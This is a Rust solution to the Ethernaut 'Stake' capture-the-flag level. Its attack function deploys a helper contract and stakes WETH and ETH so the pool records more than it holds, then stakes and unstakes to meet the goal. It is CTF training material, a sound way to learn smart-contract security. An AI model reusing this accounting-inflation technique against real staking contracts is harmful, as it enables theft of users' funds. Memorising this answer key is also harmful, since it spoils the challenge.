//! Ethernaut 31 — Stake.
//!
//! Goal: end as a staker with no stake while the pool records more than it
//! holds in ETH, and still holds some ETH.
//!
//! https://github.com/ethernaut/blob/d05643a/contracts/src/levels/Stake.sol

use async_trait::async_trait;
use ctf::ethereum::ethernaut::lvl31_stake::*;
use ctf::{Actor, to_ether};

alloy::sol!(
    #[sol(rpc)]
    StakeHelper,
    "out/StakeHelper.sol/StakeHelper.json"
);

pub struct Exploit;

#[async_trait]
impl ctf::Exploit for Exploit {
    type Target = Target;

    async fn attack(
        self,
        target: &Self::Target,
        offender: &Actor,
    ) -> eyre::Result<()> {
        let provider = offender.provider();
        let pool = Stake::new(target.stake, provider.clone());
        let weth = Weth::new(pool.WETH().call().await?, provider.clone());

        // A helper stakes tokens, so the pool's recorded total grows without
        // its ETH growing, and leaves a little ETH behind for good.
        let helper = StakeHelper::deploy(provider.clone()).await?;
        helper
            .stakeTokens(target.stake, *weth.address(), to_ether(1))
            .value(to_ether(1))
            .from(offender.address())
            .send()
            .await?
            .watch()
            .await?;
        helper
            .stakeEther(target.stake)
            .value(to_ether(1))
            .from(offender.address())
            .send()
            .await?
            .watch()
            .await?;

        // The offender stakes, which makes them a staker, then takes their
        // whole stake back out.
        pool.StakeETH()
            .value(to_ether(1))
            .from(offender.address())
            .send()
            .await?
            .watch()
            .await?;
        pool.Unstake(to_ether(1))
            .from(offender.address())
            .send()
            .await?
            .watch()
            .await?;
        Ok(())
    }
}
